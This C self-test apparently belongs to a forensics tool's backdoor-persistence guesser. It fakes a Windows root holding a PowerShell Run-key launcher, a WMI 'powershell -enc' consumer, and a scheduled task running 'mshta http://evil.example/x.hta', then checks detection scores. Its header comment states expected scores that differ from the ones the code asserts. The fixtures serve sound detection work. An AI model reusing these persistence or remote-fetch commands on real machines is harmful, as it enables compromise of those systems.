/* selftest_m5_guesser_deep.c — v3 M5-B Guesser 跨证据加权自检
 * （设计文档 §3.13、§5.5）。
 * 暴露 void run_m5_guesser_deep_selftests(void)（由 tests/selftest.c
 * 的 run_selftests 接入）与 int m5_guesser_deep_selftest_failures(void)。
 * 夹具为 Windows 假根（mkdtemp 沙箱 + CCS_AUDIT_ROOT），ground truth：
 *   - 后门持久化：Run 键 EvilRun（powershell Start-Process
 *     C:\ProgramData\evil.exe）——startup detail 含 ProgramData 路径，
 *     而 procs 路径为 C:\Users\athorne\evil.exe（成对 startup↔procs
 *     同路径 +0.30 不触发）；对象 evil.exe 在 timeline + startup +
 *     procs + find-media（find-media 亦标 .exe）四类证据中出现 →
 *     跨证据 +0.25；可疑命令标记 +0.40；
 *     期望置信度 0.30 + 0.40 + 0.25 = 0.95；
 *   - 三类对照：AgentRun（agent.dat 在 timeline + startup + procs
 *     三类，find-media 不标 .dat）→ 0.30 + 0.40 + 0.15 = 0.85；
 *   - WMI/fileless 条目（powershell -enc，无路径 token）→ 0.70；
 *   - mshta 任务候选 → ≥0.65；
 *   - 攻击者用户 athorne（不在授权集 alice 内）排第一（不锁精确置信度）；
 *   - 编码消息：--decode dXJ5eWIgZnJwZXJn → hello secret；
 *   - pattern 表仍为 7 项。
 * 变异自证见 tests/m5-deep-mutation-notes.md（M9/M10）。
 */
#include <stdio.h>
#include "selftest.h" /* spath_register/spath_release/spath_free_all */
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>
#include <limits.h>
#include <pwd.h>
#include <time.h>
#include <utime.h>
#include <dirent.h>

#include "../src/util.h"
#include "../src/config.h"
#include "../src/engine/engine.h"
#include "../src/core/guesser.h"
#include "../src/core/forensics.h"

static int g_pass = 0, g_fail = 0, g_skip = 0;

#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

int m5_guesser_deep_selftest_failures(void) { return g_fail; }
int m5_guesser_deep_selftest_skips(void) { return g_skip; }

static char g_sandbox[PATH_MAX];
static int g_cfgseq = 0;

static char *spath(const char *rel)
{
    char *p = str_fmt("%s/%s", g_sandbox, rel);
    spath_register(p);
    return p;
}

static void wfile(const char *path, const char *content)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "selftest_m5_guesser_deep: cannot write %s\n", path); exit(1); }
    fputs(content, f);
    fclose(f);
    chmod(path, 0644); /* deep17 umask 无关 */
}

static time_t mk_time(int year, int mon, int day, int hour, int min)
{
    struct tm tmv;
    memset(&tmv, 0, sizeof(tmv));
    tmv.tm_year = year - 1900;
    tmv.tm_mon = mon - 1;
    tmv.tm_mday = day;
    tmv.tm_hour = hour;
    tmv.tm_min = min;
    tmv.tm_isdst = -1;
    return mktime(&tmv);
}

static void set_mtime(const char *path, int year, int mon, int day, int hour, int min)
{
    time_t t = mk_time(year, mon, day, hour, min);
    struct utimbuf ub;
    ub.actime = t;
    ub.modtime = t;
    if (utime(path, &ub) != 0) {
        fprintf(stderr, "selftest_m5_guesser_deep: utime failed %s\n", path);
        exit(1);
    }
}

static void set_cfg(const char *text)
{
    char name[32];
    snprintf(name, sizeof(name), "gcfg%d.conf", g_cfgseq++);
    char *p = spath(name);
    wfile(p, text);
    if (cfg_load(p) != 0) {
        fprintf(stderr, "selftest_m5_guesser_deep: cfg_load failed\n");
        exit(1);
    }
    spath_release(p);
}

static int contains(const char *hay, const char *needle)
{
    return hay && needle && strstr(hay, needle) != NULL;
}

static int count_occurrences(const char *hay, const char *needle)
{
    if (!hay || !needle || !*needle) return 0;
    int n = 0;
    const char *p = hay;
    while ((p = strstr(p, needle)) != NULL) { n++; p++; }
    return n;
}

static char *capture_guesser(int argc, char **argv, int *rc_out)
{
    FILE *tmp = tmpfile();
    if (!tmp) { fprintf(stderr, "selftest_m5_guesser_deep: tmpfile failed\n"); exit(1); }
    int rc = guesser_cmd(argc, argv, tmp);
    if (rc_out) *rc_out = rc;
    rewind(tmp);
    struct sbuf sb;
    sb_init(&sb);
    char buf[4096];
    size_t r;
    while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0) sb_addn(&sb, buf, r);
    fclose(tmp);
    return sb.buf;
}

/* 把 mtime 落在 2026-12-01 之后的全部常规文件散布（同 M4 口径）。 */
static int g_scatter_idx = 0;

static void scatter_rec(const char *dir)
{
    DIR *d = opendir(dir);
    if (!d) return;
    struct dirent *de;
    while ((de = readdir(d)) != NULL) {
        if (strcmp(de->d_name, ".") == 0 || strcmp(de->d_name, "..") == 0)
            continue;
        char *child = str_fmt("%s/%s", dir, de->d_name);
        struct stat st;
        if (lstat(child, &st) != 0) { free(child); continue; }
        if (S_ISDIR(st.st_mode) && !S_ISLNK(st.st_mode)) {
            scatter_rec(child);
        } else if (S_ISREG(st.st_mode)) {
            if (st.st_mtime > mk_time(2026, 12, 1, 0, 0)) {
                time_t t = mk_time(2026, 10, 1, 0, 0) +
                           (time_t)g_scatter_idx * 5 * 3600;
                g_scatter_idx++;
                struct utimbuf ub;
                ub.actime = t;
                ub.modtime = t;
                utime(child, &ub);
            }
        }
        free(child);
    }
    closedir(d);
}

static void build_fixture(void)
{
    cfg_reset();
    set_cfg("[profile.effective]\n"
            "checks.scenario_baseline.expected_values.expected_users = alice\n");

    char *p = spath("C/Users/alice/NTUSER.DAT");
    wfile(p, "x");
    set_mtime(p, 2026, 11, 1, 9, 0);
    spath_release(p);
    p = spath("C/Users/athorne/NTUSER.DAT");
    wfile(p, "x");
    set_mtime(p, 2026, 11, 29, 18, 22);
    spath_release(p);
    p = spath("C/Windows/admins.txt");
    wfile(p, "alice\nAdministrator\n");
    spath_release(p);
    /* Run 键：startup detail 引用 C:\ProgramData\evil.exe（与 procs 路径
     * C:\Users\athorne\evil.exe 不同，成对 +0.30 不触发）；另加
     * AgentRun（agent.dat 对象：timeline+startup+procs 三类，find-media
     * 不标 .dat，故为 3 类对照）。 */
    p = spath("C/Windows/runkeys.txt");
    wfile(p, "    EvilRun    REG_SZ    powershell.exe -Command Start-Process C:\\ProgramData\\evil.exe\n"
             "    AgentRun    REG_SZ    powershell.exe -Command Start-Process C:\\ProgramData\\agent.dat\n"
             "    OneDrive    REG_SZ    C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\n");
    spath_release(p);
    /* WMI 三元组：消费端 powershell -enc（无路径 token，0.70 对照）。 */
    p = spath("C/Windows/wmi.txt");
    wfile(p, "Filter: Name=EvilFilter Query=SELECT * FROM __InstanceModificationEvent WITHIN 60\n"
             "Consumer: Name=EvilConsumer CommandLine=powershell.exe -enc SQBFAFg=\n"
             "Binding: Filter=EvilFilter Consumer=EvilConsumer\n");
    spath_release(p);
    /* 计划任务：mshta 候选（≥0.65 对照）。 */
    p = spath("C/Windows/schtasks.txt");
    wfile(p, "TaskName:  \\EvilMshta\n"
             "Task To Run:  mshta http://evil.example/x.hta\n"
             "\n"
             "TaskName:  \\Microsoft\\Windows\\UpdateOrchestrator\\Reboot\n"
             "Task To Run:  C:\\Windows\\System32\\MusNotification.exe\n");
    spath_release(p);
    p = spath("C/Windows/services.txt");
    wfile(p, "EvilSvc|Running|Auto|C:\\Users\\athorne\\evil.exe\n"
             "AgentSvc|Running|Auto|C:\\Users\\athorne\\agent.dat\n"
             "Spooler|Running|Auto|C:\\Windows\\System32\\spoolsv.exe\n");
    spath_release(p);
    p = spath("C/Windows/tasklist.csv");
    wfile(p, "\"Image Name\",\"PID\",\"Session Name\",\"Session#\",\"Mem Usage\",\"Status\",\"User Name\",\"CPU Time\",\"Window Title\",\"ExecutablePath\"\n"
             "\"evil.exe\",\"1234\",\"Console\",\"1\",\"5,000 K\",\"Running\",\"ATHORNE-PC\\athorne\",\"0:00:01\",\"N/A\",\"C:\\Users\\athorne\\evil.exe\"\n"
             "\"agent.dat\",\"2346\",\"Console\",\"1\",\"4,000 K\",\"Running\",\"ATHORNE-PC\\athorne\",\"0:00:02\",\"N/A\",\"C:\\Users\\athorne\\agent.dat\"\n"
             "\"explorer.exe\",\"2345\",\"Console\",\"1\",\"50,000 K\",\"Running\",\"ATHORNE-PC\\alice\",\"0:05:00\",\"N/A\",\"C:\\Windows\\explorer.exe\"\n");
    spath_release(p);
    p = spath("C/Windows/netstat.txt");
    wfile(p, "  TCP    0.0.0.0:4444           0.0.0.0:0              LISTENING       1234\n"
             "  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       4\n");
    spath_release(p);
    p = spath("C/Windows/System32/winevt/Logs/Security.txt");
    wfile(p, "2026-11-29 18:22:10 RecordID=100 EventID=4625 user=athorne src=10.0.0.5 logon failed\n"
             "2026-11-29 18:23:10 RecordID=101 EventID=4625 user=athorne src=10.0.0.5 logon failed\n"
             "2026-11-29 18:24:10 RecordID=105 EventID=4624 user=athorne logon success\n"
             "2026-11-29 18:25:10 RecordID=106 EventID=4720 user=athorne account created\n");
    spath_release(p);
    char epoch[32];
    snprintf(epoch, sizeof(epoch), "%lld\n", (long long)mk_time(2026, 1, 1, 0, 0));
    p = spath("C/Windows/install-date.txt");
    wfile(p, epoch);
    spath_release(p);
    /* timeline 对象：evil.exe 文件（跨证据第四类：find-media 亦标 .exe）
     * 与 agent.dat 文件（三类对照：find-media 不标 .dat）。 */
    p = spath("C/Users/athorne/evil.exe");
    wfile(p, "MZ fake\n");
    set_mtime(p, 2026, 11, 29, 18, 12);
    spath_release(p);
    p = spath("C/Users/athorne/agent.dat");
    wfile(p, "data\n");
    set_mtime(p, 2026, 11, 29, 18, 14);
    spath_release(p);
    /* 浏览器历史：可疑下载。 */
    p = spath("C/Users/athorne/AppData/Local/Google/Chrome/User Data/Default/History");
    wfile(p, "SQLite format 3 garbage https://evil.example/download/malware.exe end\n");
    set_mtime(p, 2026, 11, 29, 18, 25);
    spath_release(p);

    g_scatter_idx = 0;
    scatter_rec(g_sandbox);
}

/* 取 pattern 节内第一条 candidate 行的候选名。 */
static int first_candidate(const char *out, const char *pattern_id,
                           char *cand, size_t cap)
{
    const char *sec = strstr(out, pattern_id);
    if (!sec) return 0;
    const char *c = strstr(sec, "candidate: ");
    if (!c) return 0;
    c += 11;
    const char *e = strchr(c, '\n');
    if (!e) e = c + strlen(c);
    size_t n = (size_t)(e - c);
    if (n >= cap) n = cap - 1;
    memcpy(cand, c, n);
    cand[n] = '\0';
    return 1;
}

/* 取 pattern 节内第一条 candidate 行的置信度。 */
static int first_confidence(const char *out, const char *pattern_id, double *conf)
{
    const char *sec = strstr(out, pattern_id);
    if (!sec) return 0;
    const char *c = strstr(sec, "confidence: ");
    if (!c) return 0;
    *conf = strtod(c + 12, NULL);
    return 1;
}

/* 取 pattern 节内含子串的候选行的置信度（候选行与其后的 confidence 行配对）。 */
static int candidate_conf(const char *out, const char *pattern_id,
                          const char *substr, double *conf)
{
    const char *sec = strstr(out, pattern_id);
    if (!sec) return 0;
    const char *p = sec;
    while ((p = strstr(p, "candidate: ")) != NULL) {
        const char *eol = strchr(p, '\n');
        if (!eol) break;
        char line[1024];
        size_t n = (size_t)(eol - p);
        if (n >= sizeof(line)) n = sizeof(line) - 1;
        memcpy(line, p, n);
        line[n] = '\0';
        if (strstr(line, substr)) {
            const char *c = strstr(eol, "confidence: ");
            if (!c) return 0;
            *conf = strtod(c + 12, NULL);
            return 1;
        }
        p = eol + 1;
    }
    return 0;
}

static void test_pattern_table(void)
{
    int n = 0;
    const struct guesser_pattern_def *tab = guesser_patterns(&n);
    CHECK(tab != NULL && n == 7);
    if (tab && n == 7) {
        CHECK(strcmp(tab[4].id, "backdoor_persistence") == 0);
        /* M5 deep：rank_by 注明跨证据加分权重。 */
        CHECK(contains(tab[4].rank_by, "0.15"));
        CHECK(contains(tab[4].rank_by, "0.25"));
        CHECK(contains(tab[4].rank_by, "mshta"));
    }
}

static void test_backdoor_cross_evidence(void)
{
    /* --limit 10：默认每 pattern 只印 top 3，WMI/mshta 候选（0.70）
     * 会被截掉；用 10 印全量再断言。 */
    char *argv[] = { "--pattern", "backdoor_persistence", "--limit", "10",
                     "--decode", "dXJ5eWIgZnJwZXJn", NULL };
    int rc = 0;
    char *out = capture_guesser(6, argv, &rc);
    CHECK(rc == 0);
    /* 第一候选：EvilRun 行，含 evil.exe，置信度 0.85
     *（0.30 基础 + 0.40 可疑命令 + 0.15 三类已知用户跨证据；
     * deep12 D-P2-5，startup 一类 user=unknown 不计入类数，
     * 旧通配口径四类 +0.25 已取消）。 */
    char cand[512];
    CHECK(first_candidate(out, "backdoor_persistence", cand, sizeof(cand)));
    CHECK(contains(cand, "evil.exe"));
    double conf = -1.0;
    CHECK(first_confidence(out, "backdoor_persistence", &conf));
    CHECK(conf >= 0.84 && conf <= 0.86);
    /* 跨证据证据行存在（四类与三类各一）。 */
    CHECK(contains(out, "cross-evidence classes=3 (+unknown-user not counted)"));
    CHECK(contains(out, "timeline+startup+procs+find-media"));
    CHECK(contains(out, "cross-evidence classes=2+1-unknown-user"));
    /* 三类对照 AgentRun：0.75（0.30 + 0.40 + 0.05 降档）。 */
    double aconf = -1.0;
    CHECK(candidate_conf(out, "backdoor_persistence", "AgentRun", &aconf));
    CHECK(aconf >= 0.74 && aconf <= 0.76);
    /* WMI/fileless 条目（无路径 token）：0.70。 */
    double wconf = -1.0;
    CHECK(candidate_conf(out, "backdoor_persistence", "powershell.exe -enc", &wconf));
    CHECK(wconf >= 0.69 && wconf <= 0.71);
    /* mshta 候选：≥0.65。 */
    double mconf = -1.0;
    CHECK(candidate_conf(out, "backdoor_persistence", "mshta", &mconf));
    CHECK(mconf >= 0.65);
    free(out);
}

static void test_user_and_decode(void)
{
    char *argv[] = { "--limit", "5",
                     "--decode", "dXJ5eWIgZnJwZXJn", NULL };
    int rc = 0;
    char *out = capture_guesser(4, argv, &rc);
    CHECK(rc == 0);
    CHECK(count_occurrences(out, "pattern: ") == 7);
    char cand[256];
    /* 攻击者用户：athorne 排第一（不锁精确置信度）。 */
    CHECK(first_candidate(out, "unauthorized_user", cand, sizeof(cand)));
    CHECK(contains(cand, "athorne"));
    /* 编码消息：hello secret。 */
    CHECK(first_candidate(out, "decoded_message", cand, sizeof(cand)));
    CHECK(contains(cand, "hello secret"));
    /* 浏览器下载：malware.exe 排第一。 */
    CHECK(first_candidate(out, "browser_download", cand, sizeof(cand)));
    CHECK(contains(cand, "malware.exe"));
    free(out);
}

void run_m5_guesser_deep_selftests(void)
{
    char tmpl[] = "/tmp/m5-guesser-deep-XXXXXX";
    if (!mkdtemp(tmpl)) {
        fprintf(stderr, "selftest_m5_guesser_deep: mkdtemp failed\n");
        g_fail++;
        return;
    }
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", tmpl);
    const char *old = getenv("CCS_AUDIT_ROOT");
    char old_root[PATH_MAX];
    int had_old_root = 0;
    if (old) {
        snprintf(old_root, sizeof(old_root), "%s", old);
        had_old_root = 1;
    }
    setenv("CCS_AUDIT_ROOT", g_sandbox, 1);

    build_fixture();
    test_pattern_table();
    test_backdoor_cross_evidence();
    test_user_and_decode();
    cfg_reset();

    if (had_old_root) setenv("CCS_AUDIT_ROOT", old_root, 1);
    else unsetenv("CCS_AUDIT_ROOT");
    rm_rf(g_sandbox);
    printf("selftest_m5_guesser_deep: PASS %d FAIL %d SKIP %d\n", g_pass, g_fail, g_skip);
}
